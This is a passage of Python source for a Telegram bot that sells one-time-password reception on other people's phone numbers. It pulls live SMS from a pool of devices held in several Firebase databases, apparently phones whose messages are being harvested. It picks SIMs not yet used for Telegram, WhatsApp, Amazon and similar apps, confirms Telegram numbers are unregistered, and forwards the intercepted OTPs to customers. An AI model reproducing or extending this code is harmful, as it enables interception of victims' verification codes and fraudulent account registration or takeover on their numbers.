            if d.id in seen_cand_ids or d.id in exclude_device_ids or d.id in busy_devs or d.id in DELETED_DEVICES:
                continue
            valid_nums = [
                n for n in d.numbers 
                if _is_valid_phone(n) 
                and str(n) not in busy_nums 
                and _clean_10(n) not in busy_nums
                and _clean_10(n) not in temp_skipped
                and not is_number_used_for_app(app_key, n)
            ]
            if valid_nums:
                candidates.append(d)

    if not candidates:
        tlog(f"⚠️ Allocation failed for {app_key} user {chat_id}: zero fresh candidates in pool (fresh<=4h/8h/24h).")
        return None, None, None

    # DIVERSIFIED DATABASE SELECTION:
    # Group candidates by database tag/URL and interleave round-robin
    def _dev_ts(d: Device) -> float:
        ts = getattr(d, "timestamp", 0) or 0
        ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
        return ts_sec

    by_db: dict[str, list[Device]] = {}
    for c in candidates:
        db_key = str(getattr(c, "db_tag", "") or getattr(c, "base_url", "")).strip()
        by_db.setdefault(db_key, []).append(c)

    for db_key in by_db:
        by_db[db_key].sort(key=_dev_ts, reverse=True)

    sorted_db_keys = sorted(by_db.keys(), key=lambda k: _dev_ts(by_db[k][0]), reverse=True)

    interleaved_candidates: list[Device] = []
    max_per_db = 8
    for r_idx in range(max_per_db):
        for k in sorted_db_keys:
            if len(by_db[k]) > r_idx:
                interleaved_candidates.append(by_db[k][r_idx])

    candidates = interleaved_candidates if interleaved_candidates else candidates

    # Probe candidates concurrently. A device is only usable if its LATEST SMS is genuinely recent.
    sem = asyncio.Semaphore(25)
    probe_stats = {"no_sms": 0, "stale": 0, "used": 0, "ok": 0, "error": 0}

    async def _probe_cand(c: Device, max_sms_age: int):
        async with sem:
            try:
                limit_n = 50 if app_key in ("telegram", "facebook", "whatsapp") else 20
                probe_res = None
                try:
                    probe_res = await asyncio.wait_for(fb_get(f"{c.sms_path}?orderBy=%22%24key%22&limitToLast={limit_n}", c.base_url), timeout=3.5)
                except Exception:
                    pass
                if not isinstance(probe_res, dict) or not probe_res:
                    try:
                        probe_res = await asyncio.wait_for(fb_get(c.sms_path, c.base_url), timeout=3.5)
                    except Exception:
                        pass
                if isinstance(probe_res, dict) and probe_res:
                    latest_pts = 0
                    has_target_app = False
                    valid_sms_count = 0
                    for p_k, p_val in probe_res.items():
                        if isinstance(p_val, dict):
                            b = p_val.get("body") or p_val.get("message") or p_val.get("text") or ""
                            s = p_val.get("sender") or p_val.get("from") or ""
                            if is_spam_sms(s, b, str(p_k)):
                                continue
                            valid_sms_count += 1
                            if not p_val.get("_key"):
                                p_val["_key"] = str(p_k)
                            _, _, _, pts = parse_sms_datetime(p_val)
                            if pts and pts > latest_pts:
                                latest_pts = pts

                            # Check target app footprint
                            comb = f"{str(s or '').lower()} {str(b or '').lower()}"
                            clean_s_chk = str(s or '').upper().strip()
                            if app_key == "telegram":
                                if (
                                    clean_s_chk in ("514016", "514014", "514017", "514018", "514019", "514015") or
                                    any(tag in clean_s_chk for tag in ("TELEGR", "TGRAM", "TLGRAM", "TGCODE", "TELEGA", "TRUAPT", "TRUCAL", "TRUCL", "TCALL", "TRUECL", "TRUECALLER")) or
                                    bool(re.search(r'\b(telegram|tgcode|tg\s*code|t\.me|trucal|truecaller)\b', comb, re.I))
                                ):
                                    has_target_app = True
                                    for num in c.numbers:
                                        mark_number_used_for_app("telegram", num)
                            elif is_sms_matching_app(b, s, app_key, str(p_k)):
                                has_target_app = True
                                for num in c.numbers:
                                    mark_number_used_for_app(app_key, num)
                    if has_target_app:
                        probe_stats["used"] += 1
                        return None  # Already used for this app!
                    if valid_sms_count == 0 or not latest_pts:
                        probe_stats["no_sms"] += 1
                        return None
                    sms_age = time.time() - latest_pts
                    if sms_age < -120 or sms_age > max_sms_age:
                        probe_stats["stale"] += 1
                        return None
                    c.status = "online"
                    c.has_sms = True
                    c.timestamp = int(latest_pts * 1000)
                    probe_stats["ok"] += 1
                    return c
            except Exception:
                probe_stats["error"] += 1
        return None

    chosen_device = None
    target_num = None

    # Probe Batch 1: top candidates with strict 45-minute freshness window
    probe_pool_1 = candidates[:60]
    tasks_1 = [asyncio.create_task(_probe_cand(c, 45 * 60)) for c in probe_pool_1]

    for fut in asyncio.as_completed(tasks_1):
        cand_dev = await fut
        if isinstance(cand_dev, Device):
            c_nums = [
                n for n in cand_dev.numbers 
                if _is_valid_phone(n) 
                and str(n) not in busy_nums 
                and _clean_10(n) not in busy_nums
                and _clean_10(n) not in temp_skipped
                and not is_number_used_for_app(app_key, n)
            ]
            if c_nums:
                if app_key == "myjio_hotstar":
                    j_nums = [n for n in c_nums if _is_jio(n, cand_dev)]
                    if not j_nums:
                        continue
                    candidate_num = j_nums[0]
                else:
                    candidate_num = c_nums[0]

                # Telegram MTProto live account verification if session string is configured
                if app_key == "telegram" and TELEGRAM_SESSION_STRING:
                    status = await is_telegram_account_unregistered(candidate_num)
                    if status is False:
                        for cn in cand_dev.numbers:
                            mark_number_used_for_app("telegram", cn)
                        continue

                chosen_device = cand_dev
                target_num = candidate_num
                break

    for t in tasks_1:
        if not t.done():
            t.cancel()

    # Probe Batch 2 (Fallback): If first batch didn't yield, probe with relaxed 2.5 hour window
    if not chosen_device or not target_num:
        probe_pool_2 = candidates[60:150] if len(candidates) > 60 else candidates[:60]
        tasks_2 = [asyncio.create_task(_probe_cand(c, 150 * 60)) for c in probe_pool_2]
        for fut in asyncio.as_completed(tasks_2):
            cand_dev = await fut
            if isinstance(cand_dev, Device):
                c_nums = [
                    n for n in cand_dev.numbers 
                    if _is_valid_phone(n) 
                    and str(n) not in busy_nums 
                    and _clean_10(n) not in busy_nums
                    and _clean_10(n) not in temp_skipped
                    and not is_number_used_for_app(app_key, n)
                ]
                if not c_nums:
                    continue
                if app_key == "myjio_hotstar":
                    j_nums = [n for n in c_nums if _is_jio(n, cand_dev)]
                    if not j_nums:
                        continue
                    candidate_num_2 = j_nums[0]
                else:
                    candidate_num_2 = c_nums[0]

                if app_key == "telegram" and TELEGRAM_SESSION_STRING:
                    status = await is_telegram_account_unregistered(candidate_num_2)
                    if status is False:
                        for cn in cand_dev.numbers:
                            mark_number_used_for_app("telegram", cn)
                        continue

                chosen_device = cand_dev
                target_num = candidate_num_2
                break
        for t in tasks_2:
            if not t.done():
                t.cancel()

    if not chosen_device or not target_num:
        tlog(f"⚠️ Allocation failed for {app_key} user {chat_id}: {min(len(candidates), 150)} probed, stats={probe_stats}.")
        return None, None, None
    tlog(f"✅ Fresh {app_key} number for {chat_id}: device {chosen_device.id} last SMS {int(time.time() - (chosen_device.timestamp or 0) / (1000 if (chosen_device.timestamp or 0) > 10**11 else 1))}s ago, stats={probe_stats}")

    op = chosen_device.get_operator(num=target_num, slot=0) if hasattr(chosen_device, "get_operator") else ""
    if not op:
        op = detect_carrier_from_number(target_num)
    if app_key == "myjio_hotstar":
        op = "Jio"
    if not op:
        op = "Active SIM"

    return chosen_device, target_num, op

def build_app_menu_text(chat_id: int = 0) -> str:
    hdr = f'<tg-emoji emoji-id="5370715282044100355">🌀</tg-emoji> <b>GET NUMBER — SELECT SERVICE / APP</b>\n━━━━━━━━━━━━━━━━━━'
    paid_info = []
    ref_info = []
    all_apps = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
    for a in all_apps:
        k = a["key"]
        cost = APP_COSTS.get(k, 0)
        req_r = APP_REFERRAL_REQ.get(k, 0)
        if req_r > 0:
            ref_info.append(f"{a['name']} ({req_r} Refs/OTP)")
        elif cost > 0:
            paid_info.append(f"{a['name']} ({cost} Cr)")

    rate_desc = f"• <b>Free Apps:</b> Daily {DAILY_FREE_APP_OTP_LIMIT} Free OTPs / day (After {DAILY_FREE_APP_OTP_LIMIT}: 1 Credit or 1 Referral/OTP)\n"
    if ref_info:
        rate_desc += f"• <b>Referral Apps:</b> {', '.join(ref_info)}\n"
    if paid_info:
        rate_desc += f"• <b>Credit Apps:</b> {', '.join(paid_info)}\n"

    quota_desc = ""
    if chat_id:
        uf = get_user_free_usage(chat_id)
        used_free = uf.get("app_otps", 0)
        u_refs = all_users.get(chat_id, {}).get("referrals", 0)
        bal = all_users.get(chat_id, {}).get("coins", 0)
        quota_desc = (
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📊 <b>Free Quota Today :</b> <code>{min(used_free, DAILY_FREE_APP_OTP_LIMIT)}/{DAILY_FREE_APP_OTP_LIMIT} Free OTPs used</code>\n"
            f"🎁 <b>Referral Balance :</b> <code>{u_refs} Referrals</code>\n"
            f"💰 <b>Wallet Credits   :</b> <code>{bal} Credits</code>\n"
        )
        active_s = ACTIVE_APP_SESSIONS.get(chat_id)
        if active_s and active_s.get("expires_at", 0) > time.time():
            s_name = active_s.get("app_name", "Service")
            s_num = active_s.get("number", "")
            rem_m = max(1, int(active_s.get("expires_at", 0) - time.time()) // 60)
            quota_desc += (
                f"━━━━━━━━━━━━━━━━━━\n"
                f'⚠️ <b>ACTIVE NUMBER:</b> <code>{s_num}</code> ({s_name})\n'
                f"<i>Waiting for OTP ({rem_m}m left). Ek baar me sirf 1 number milta hai!</i>\n"
            )

    q = (
        f"Select the application you want to receive an OTP for.\n"
        f"The bot will automatically allocate a 100% active fresh number.\n\n"
        f"{rate_desc}"
        f"{quota_desc}"
        f"━━━━━━━━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Active Duration:</b> {APP_SESSION_DURATION // 60} Minutes\n'
        f'<tg-emoji emoji-id="5165976888283234815">🚀</tg-emoji> <b>Auto Live OTP:</b> Delivered instantly in Quote\n'
        f'<tg-emoji emoji-id="5368324170671202286">🛡</tg-emoji> <i>Credits/Referrals deducted ONLY after OTP is received! No OTP = No Deduction.</i>'
    )
    return f"{hdr}\n<blockquote expandable>{q}</blockquote>\n\n<tg-emoji emoji-id=\"5350722806281676158\">✅</tg-emoji> <b>Choose your app below:</b>"

def build_app_menu_keyboard(is_admin: bool, chat_id: int = 0) -> InlineKeyboardMarkup:
    def _btn_lbl(k, name):
        if k in DISABLED_APPS:
            return f"🔴 {name} (Out of Stock)"
        r = APP_REFERRAL_REQ.get(k, 0)
        c = APP_COSTS.get(k, 0)
        if r > 0:
            return f"{name} ({r} Refs)"
        if c > 0:
            return f"{name} ({c} Cr)"
        return name

    rows = []
    if chat_id:
        act_s = ACTIVE_APP_SESSIONS.get(chat_id)
        if act_s and act_s.get("expires_at", 0) > time.time():
            act_num = act_s.get("number", "Active")
            act_app = act_s.get("app_name", "Service")
            rows.append([
                InlineKeyboardButton(f"⚡ Active: {act_app} ({act_num})", callback_data="app_view_active", icon_custom_emoji_id="5370715282044100355"),
                InlineKeyboardButton("❌ Cancel", callback_data="app_cancel", icon_custom_emoji_id="5967619945532494648")
            ])

    rows.extend([
        [
            InlineKeyboardButton(_btn_lbl("telegram", "Telegram"), callback_data="app_sel:telegram", icon_custom_emoji_id="5866355487255039002"),
            InlineKeyboardButton(_btn_lbl("facebook", "Facebook"), callback_data="app_sel:facebook", icon_custom_emoji_id="5775911576309600952"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("instagram", "Instagram"), callback_data="app_sel:instagram", icon_custom_emoji_id="5330348752739779452"),
            InlineKeyboardButton(_btn_lbl("whatsapp", "WhatsApp"), callback_data="app_sel:whatsapp", icon_custom_emoji_id="5935973359480213803"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("swiggy", "Swiggy"), callback_data="app_sel:swiggy", icon_custom_emoji_id="5449909930779774673"),
            InlineKeyboardButton(_btn_lbl("blinkit", "Blinkit"), callback_data="app_sel:blinkit", icon_custom_emoji_id="6244241334320762892"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("amazon", "Amazon"), callback_data="app_sel:amazon", icon_custom_emoji_id="5323624199753842832"),
            InlineKeyboardButton(_btn_lbl("myjio_hotstar", "MyJio + Hotstar"), callback_data="app_sel:myjio_hotstar", icon_custom_emoji_id="6111501538927053822"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("bigbasket", "Bigbasket"), callback_data="app_sel:bigbasket", icon_custom_emoji_id="5240428351063081133"),
            InlineKeyboardButton(_btn_lbl("meesho", "Meesho"), callback_data="app_sel:meesho", icon_custom_emoji_id="5217939382610207701"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("myntra", "Myntra"), callback_data="app_sel:myntra", icon_custom_emoji_id="5208573502046610594"),
            InlineKeyboardButton(_btn_lbl("railone", "Railone"), callback_data="app_sel:railone", icon_custom_emoji_id="5371073280453140645"),
        ],
        [
            InlineKeyboardButton(_btn_lbl("rebtel", "Rebtel"), callback_data="app_sel:rebtel", icon_custom_emoji_id="5386534612962915793"),
        ],
    ])
    # Append Custom Apps added from Admin Panel with Premium Emojis
    if CUSTOM_APPS:
        custom_btns = []
        for ak, ad in CUSTOM_APPS.items():
            eid = ad.get("emoji") if str(ad.get("emoji", "")).isdigit() else None
            custom_btns.append(InlineKeyboardButton(_btn_lbl(ak, ad["name"]), callback_data=f"app_sel:{ak}", icon_custom_emoji_id=eid))
        for i in range(0, len(custom_btns), 2):
            rows.append(custom_btns[i:i+2])

    if is_admin:
        rows.append([
            InlineKeyboardButton("AnyApp (Admin Live OTP)", callback_data="app_sel:anyapp", icon_custom_emoji_id="5381868856845302896")
        ])
    rows.append([
        InlineKeyboardButton("Refresh", callback_data="app_menu", icon_custom_emoji_id="5370715282044100355"),
        InlineKeyboardButton("Back to Menu", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648")
    ])
    return InlineKeyboardMarkup(rows)

def device_label(d: Device) -> str:
    if d.numbers:
        parts = []
        for i, num in enumerate(d.numbers[:2], 1):
            op = d.get_operator(num=num, slot=i-1) if hasattr(d, "get_operator") else ""
            if not op:
                op = detect_carrier_from_number(num)
            lbl = f"{op}: {num}" if op else f"SIM {i}: {num}"
            parts.append(lbl)
        return " | ".join(parts)
    op = d.get_operator(slot=0) if hasattr(d, "get_operator") else ""
    op_str = f" [{op}]" if op else ""
    return f"{d.name}{op_str} ({d.id[:8]})"

def device_list_header(devices: list[Device], page: int = 0, chat_id: int = 0, total_devices: int = 0, online_devices: int = 0) -> str:
    online_list = [d for d in devices if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)]
    online = len(online_list) if online_list else online_devices
    total = total_devices if total_devices > 0 else len(devices)

    op_counts: dict[str, int] = {"Jio": 0, "Airtel": 0, "Vi": 0, "BSNL": 0}
    for d in online_list:
        num = d.numbers[0] if d.numbers else ""
        op = d.get_operator(num=num, slot=0) if (num and hasattr(d, "get_operator")) else ""
        if not op and num:
            op = detect_carrier_from_number(num)
        if op in op_counts:
            op_counts[op] += 1
        else:
            op_counts["Other"] = op_counts.get("Other", 0) + 1

    op_lines = (
        f'• <tg-emoji emoji-id="5424972470023104089">🔥</tg-emoji> Jio: {op_counts["Jio"]} devices\n'
        f'• <tg-emoji emoji-id="5318840353510408444">🔴</tg-emoji> Airtel: {op_counts["Airtel"]} devices\n'
        f'• <tg-emoji emoji-id="5276032951342088188">💥</tg-emoji> Vi (Vodafone Idea): {op_counts["Vi"]} devices\n'
        f'• <tg-emoji emoji-id="6256052494384760637">🔵</tg-emoji> BSNL: {op_counts["BSNL"]} devices\n'
    )

    return (
        f"┏━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        f'┃  <tg-emoji emoji-id="5967507030842283316">🤪</tg-emoji> ONLINE DEVICES BY SIM   ┃\n'
        f"┗━━━━━━━━━━━━━━━━━━━━━━━━┛\n\n"
        f'<tg-emoji emoji-id="5375177250553487549">🌐</tg-emoji> Available Online Devices: {online}\n'
        f'<tg-emoji emoji-id="5215522595922779944">🟢</tg-emoji> Status: 100% Online &amp; Fresh Only\n\n'
        f'<tg-emoji emoji-id="5408854995359524419">💎</tg-emoji> SIM Operators Available:\n'
        f"{op_lines}"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f'<tg-emoji emoji-id="5422439311196834318">😀</tg-emoji> Tap any SIM operator below to get an instant random online device with live message preview. No credits will be deducted until you click Read SMS!'
    )

def device_list_keyboard(devices: list[Device], page: int = 0, chat_id: int = 0) -> InlineKeyboardMarkup:
    cleanup_expired_sessions()
    online_list = [d for d in devices if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)]

    op_groups: dict[str, list] = {"Jio": [], "Airtel": [], "Vi": [], "BSNL": []}
    for d in online_list:
        num = d.numbers[0] if d.numbers else ""
        op = d.get_operator(num=num, slot=0) if (num and hasattr(d, "get_operator")) else ""
        if not op and num:
            op = detect_carrier_from_number(num)
        if op in op_groups:
            op_groups[op].append(d)

    jio_cnt = len(op_groups["Jio"])
    airtel_cnt = len(op_groups["Airtel"])
    vi_cnt = len(op_groups["Vi"])
    bsnl_cnt = len(op_groups["BSNL"])
    total_onl = len(online_list)

    rows: list[list[InlineKeyboardButton]] = [
        [
            InlineKeyboardButton(f"Jio ({jio_cnt})", callback_data="sim_pick:Jio", icon_custom_emoji_id="5424972470023104089", style="primary"),
            InlineKeyboardButton(f"Airtel ({airtel_cnt})", callback_data="sim_pick:Airtel", icon_custom_emoji_id="5318840353510408444", style="primary")
        ],
        [
            InlineKeyboardButton(f"Vi ({vi_cnt})", callback_data="sim_pick:Vi", icon_custom_emoji_id="5276032951342088188", style="primary"),
            InlineKeyboardButton(f"BSNL ({bsnl_cnt})", callback_data="sim_pick:BSNL", icon_custom_emoji_id="6256052494384760637", style="primary")
        ],
        [
            InlineKeyboardButton(f"Any Random SIM ({total_onl})", callback_data="sim_pick:Any", icon_custom_emoji_id="5422439311196834318", style="primary")
        ],
        [
            InlineKeyboardButton("All Online Devices (List View)", callback_data="online", icon_custom_emoji_id="5208748315805499400", style="primary")
        ],
        [
            InlineKeyboardButton("Refresh", callback_data="home", icon_custom_emoji_id="5370715282044100355", style="primary"),
            InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")
        ]
    ]
    return InlineKeyboardMarkup(rows)

def online_only_keyboard(devices: list[Device], page: int = 0, chat_id: int = 0) -> InlineKeyboardMarkup:
    cleanup_expired_sessions()
    # Devices strictly filtered to verified online devices with real phone numbers:
    display_devs = [
        d for d in devices
        if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)
    ]
    if not display_devs:
        display_devs = [d for d in devices if d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)]
    if not display_devs:
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("No devices online", callback_data="noop", style="primary")],
            [InlineKeyboardButton("Refresh", callback_data="online", icon_custom_emoji_id="5370715282044100355", style="primary"),
             InlineKeyboardButton("SIM Categories", callback_data="home", style="primary")],
            [InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")]
        ])
    total_pages = max(1, (len(display_devs) + PAGE_SIZE - 1) // PAGE_SIZE)
    page        = max(0, min(page, total_pages - 1))
    start       = page * PAGE_SIZE
    page_devs   = display_devs[start : start + PAGE_SIZE]
    rows: list[list[InlineKeyboardButton]] = []
    now = time.time()
    sess = DEVICE_SESSIONS.get(chat_id)

    btn_list: list[InlineKeyboardButton] = []
    for i, d in enumerate(page_devs):
        is_my_active = (sess and sess.get("device_id") == d.id and now < sess.get("expires_at", 0))
        active_badge = " [⚡ Active]" if is_my_active else ""
        num_str = d.numbers[0][-10:] if d.numbers else ""
        op = d.get_operator(num=d.numbers[0], slot=0) if (d.numbers and hasattr(d, "get_operator")) else ""
        if not op and d.numbers:
            op = detect_carrier_from_number(d.numbers[0])
        op_tag = f"{op}: " if op else ""
        ts = d.timestamp or 0
        ts_sec = (ts / 1000.0) if ts > 10**11 else float(ts)
        is_fresh = (d.status == "online" and d.has_sms and (now - 48*3600 <= ts_sec <= now + 120))
        status_prefix = "" if is_fresh else "⏸ "
        lbl = f"{status_prefix}{op_tag}{num_str}{active_badge}" if num_str else f"{status_prefix}Device {start + i + 1}{active_badge}"
        btn_list.append(InlineKeyboardButton(
            lbl,
            callback_data=f"sel:{d.id}",
            icon_custom_emoji_id="5208748315805499400",
            style="primary"
        ))
    for j in range(0, len(btn_list), 2):
        rows.append(btn_list[j : j + 2])

    nav: list[InlineKeyboardButton] = []
    if page > 0: nav.append(InlineKeyboardButton("Prev", callback_data=f"onl:{page - 1}", icon_custom_emoji_id="5967619945532494648", style="primary"))
    nav.append(InlineKeyboardButton(f"📄 {page + 1}/{total_pages}", callback_data="noop", icon_custom_emoji_id="5373318693650458620", style="primary"))
    if page < total_pages - 1: nav.append(InlineKeyboardButton("Next", callback_data=f"onl:{page + 1}", icon_custom_emoji_id="5217665157538270880", style="primary"))
    if nav:
        rows.append(nav)
    rows.append([
        InlineKeyboardButton("Refresh", callback_data=f"onl:{page}", icon_custom_emoji_id="5370715282044100355", style="primary"),
        InlineKeyboardButton("SIM Categories", callback_data="home", style="primary")
    ])
    rows.append([InlineKeyboardButton("Close", callback_data="close_msg", icon_custom_emoji_id="5967619945532494648", style="danger")])
    return InlineKeyboardMarkup(rows)

def detect_sms_target_number(sms: dict, dev_numbers: list[str]) -> str:
    """Detect exactly which SIM number this SMS/OTP arrived on."""
    if len(dev_numbers) == 1:
        return dev_numbers[0]

    # 1. Check direct fields in the incoming SMS
    for field in ("to", "phone", "phoneNumber", "phone_number", "number", "sim_number", "address", "receiver", "dest", "recipient", "line1Number", "msisdn", "mobNo"):
        val = sms.get(field)
        if val:
            fn = fmt_num(str(val))
            if fn:
                if not dev_numbers or fn in dev_numbers:
                    return fn
                clean_val = re.sub(r"\D", "", fn)[-10:]
                for num in dev_numbers:
                    if re.sub(r"\D", "", num)[-10:] == clean_val:
                        return num

    # 2. Check simSlot (0 = SIM 1, 1 = SIM 2)
    slot = sms.get("simSlot") if sms.get("simSlot") is not None else sms.get("sim")
    if slot is not None and dev_numbers:
        try:
            s_idx = int(slot)
            if 0 <= s_idx < len(dev_numbers):
                return dev_numbers[s_idx]
        except Exception:
            pass

    # 3. Check message body for full 10 digits or last 4 digits
    body = str(sms.get("message") or sms.get("body") or sms.get("text") or sms.get("msg") or "")
    clean_digits = re.sub(r"\D", "", body)
    if dev_numbers:
        for num in dev_numbers:
            digits_10 = re.sub(r"\D", "", num)[-10:]
            digits_last4 = digits_10[-4:]
            if digits_10 and digits_10 in clean_digits:
                return num
            if digits_last4 and (f"xxxxxx{digits_last4}" in body or f"xxxx{digits_last4}" in body or f"XX{digits_last4}" in body or f"xx{digits_last4}" in body):
                return num
        # Default to primary SIM
        return dev_numbers[0]

    # If dev_numbers was empty, check 10-digit Indian number in body
    m = re.search(r"\b([6-9]\d{9})\b", body)
    if m:
        fn = fmt_num(m.group(1))
        if fn:
            return fn

    return "N/A"

def format_time_ago(sms: dict) -> tuple[str, str]:
    """Format when the SMS was received (rel_time, time_part)."""
    date_str, time_str, rel_str, _ = parse_sms_datetime(sms)
    full_str = f"{date_str} {time_str}".strip()
    return rel_str, full_str

def is_recent_sms(sms: dict, max_age_seconds: int = 7200) -> bool:
    """True if SMS arrived recently, accounting for IST timezone (+5:30) and device clock skew."""
    _, _, _, ts_val = parse_sms_datetime(sms)
    if not ts_val:
        return True
    now = time.time()
    diff = now - ts_val
    if diff > max_age_seconds:
        return False
    if diff < -86400:
        return False
    return True

def format_sms_block(sms: dict, device: Device) -> tuple[str, Optional[str]]:
    body = sms.get("body") or sms.get("message") or sms.get("text") or sms.get("msg") or ""
    otp = str(sms.get("otp") or "").strip() or extract_otp(body)
    date_str, time_str, rel_str, _ = parse_sms_datetime(sms)
    target_num = detect_sms_target_number(sms, device.numbers)
    sender = sms.get("sender") or sms.get("from") or "Unknown"

    clean_body = html.escape(str(body).strip())
    if len(clean_body) > 600:
        clean_body = clean_body[:600] + "..."
    clean_sender = html.escape(str(sender).strip())
    clean_num = html.escape(str(target_num).strip())

    # Fallback if clean_num is N/A or empty
    if clean_num in ("N/A", "None", "Unknown", ""):
        if device.numbers:
            clean_num = html.escape(str(device.numbers[0]).strip())
        else:
            m = re.search(r"\b([6-9]\d{9})\b", str(device.device_info or ""))
            if m:
                cand_fn = fmt_num(m.group(1))
                if cand_fn:
                    device.numbers.append(cand_fn)
                    clean_num = cand_fn

    op = device.get_operator(num=clean_num, sms=sms) if hasattr(device, "get_operator") else ""
    if not op and device.numbers and clean_num in device.numbers:
        sim_idx = device.numbers.index(clean_num)
        op = device.get_operator(slot=sim_idx, sms=sms) if hasattr(device, "get_operator") else ""
    if not op:
        op = detect_carrier_from_sms(sms) or detect_carrier_from_number(clean_num)
        if op and hasattr(device, "merge_operators") and clean_num and clean_num not in ("N/A", "None", "Unknown", ""):
            device.merge_operators({"slots": [op], "numbers": {clean_num: op}})

    has_real_num = bool(clean_num and clean_num not in ("N/A", "None", "Unknown", ""))

    if has_real_num:
        if op:
            sim_label = f"{op} ({clean_num})"
        elif device.numbers and clean_num in device.numbers:
            sim_idx = device.numbers.index(clean_num) + 1
            sim_label = f"SIM {sim_idx} ({clean_num})"
        elif len(device.numbers) == 1:
            sim_label = f"SIM 1 ({clean_num})"
        else:
            sim_label = clean_num
    else:
        if op:
            sim_label = f"{op} Line (Active)"
        elif device.name:
            sim_label = f"{device.name} Line"
        else:
            sim_label = "Active SIM Line"

    time_display = f"{time_str} ({rel_str})" if (time_str and rel_str) else (time_str or rel_str or "Recently")

    quote_lines = []
    quote_lines.append(f'<tg-emoji emoji-id="5253742260054409879">📩</tg-emoji> <b>SMS RECEIVED</b>')
    if otp:
        quote_lines.append(f'<tg-emoji emoji-id="5368597794447726937">🔢</tg-emoji> <b>OTP:</b> <code>{otp}</code>')

    quote_lines.append(f'<tg-emoji emoji-id="6138853050309150669">📱</tg-emoji> <b>Number:</b> <code>{sim_label}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5774007681731795134">👤</tg-emoji> <b>From:</b> <code>{clean_sender}</code>')
    if date_str:
        quote_lines.append(f'<tg-emoji emoji-id="5413879192267805083">🗓</tg-emoji> <b>Date:</b> <code>{date_str}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5215394081911351762">⏰</tg-emoji> <b>Time:</b> <code>{time_display}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>Message:</b>\n{clean_body}')

    quote_content = "\n".join(quote_lines)
    block = f"<blockquote expandable>{quote_content}</blockquote>"
    return block, otp

def auto_forward_msg(sms: dict, device: Device) -> str:
    body = sms.get("body") or sms.get("message") or sms.get("text") or sms.get("msg") or ""
    otp = str(sms.get("otp") or "").strip() or extract_otp(body)
    date_str, time_str, rel_str, _ = parse_sms_datetime(sms)
    target_num = detect_sms_target_number(sms, device.numbers)
    sender = sms.get("sender") or sms.get("from") or "Unknown"

    clean_body = html.escape(str(body).strip())
    if len(clean_body) > 600:
        clean_body = clean_body[:600] + "..."
    clean_sender = html.escape(str(sender).strip())
    clean_num = html.escape(str(target_num).strip())

    # Fallback if clean_num is N/A or empty
    if clean_num in ("N/A", "None", "Unknown", ""):
        if device.numbers:
            clean_num = html.escape(str(device.numbers[0]).strip())
        else:
            m = re.search(r"\b([6-9]\d{9})\b", str(device.device_info or ""))
            if m:
                cand_fn = fmt_num(m.group(1))
                if cand_fn:
                    device.numbers.append(cand_fn)
                    clean_num = cand_fn

    op = device.get_operator(num=clean_num, sms=sms) if hasattr(device, "get_operator") else ""
    if not op and device.numbers and clean_num in device.numbers:
        sim_idx = device.numbers.index(clean_num)
        op = device.get_operator(slot=sim_idx, sms=sms) if hasattr(device, "get_operator") else ""
    if not op:
        op = detect_carrier_from_sms(sms) or detect_carrier_from_number(clean_num)
        if op and hasattr(device, "merge_operators") and clean_num and clean_num not in ("N/A", "None", "Unknown", ""):
            device.merge_operators({"slots": [op], "numbers": {clean_num: op}})

    has_real_num = bool(clean_num and clean_num not in ("N/A", "None", "Unknown", ""))

    if has_real_num:
        if op:
            sim_label = f"{op} ({clean_num})"
        elif device.numbers and clean_num in device.numbers:
            sim_idx = device.numbers.index(clean_num) + 1
            sim_label = f"SIM {sim_idx} ({clean_num})"
        elif len(device.numbers) == 1:
            sim_label = f"SIM 1 ({clean_num})"
        else:
            sim_label = clean_num
    else:
        if op:
            sim_label = f"{op} Line (Active)"
        elif device.name:
            sim_label = f"{device.name} Line"
        else:
            sim_label = "Active SIM Line"

    time_display = f"{time_str} ({rel_str})" if (time_str and rel_str) else (time_str or rel_str or "Recently")

    if otp:
        header = '<tg-emoji emoji-id="5368689436164923360">⚡</tg-emoji> <b>LIVE OTP RECEIVED</b>\n━━━━━━━━━━━━━━━━━━'
    else:
        header = '<tg-emoji emoji-id="5368689436164923360">📩</tg-emoji> <b>LIVE SMS RECEIVED</b>\n━━━━━━━━━━━━━━━━━━'

    quote_lines = []
    quote_lines.append(f'<tg-emoji emoji-id="5253742260054409879">📩</tg-emoji> <b>SMS RECEIVED</b>')
    if otp:
        quote_lines.append(f'<tg-emoji emoji-id="5368597794447726937">🔢</tg-emoji> <b>OTP:</b> <code>{otp}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="6138853050309150669">📱</tg-emoji> <b>Number:</b> <code>{sim_label}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5774007681731795134">👤</tg-emoji> <b>From:</b> <code>{clean_sender}</code>')
    if date_str:
        quote_lines.append(f'<tg-emoji emoji-id="5413879192267805083">🗓</tg-emoji> <b>Date:</b> <code>{date_str}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5215394081911351762">⏰</tg-emoji> <b>Time:</b> <code>{time_display}</code>')
    quote_lines.append(f'<tg-emoji emoji-id="5296258510684712098">💬</tg-emoji> <b>Message:</b>\n{clean_body}')

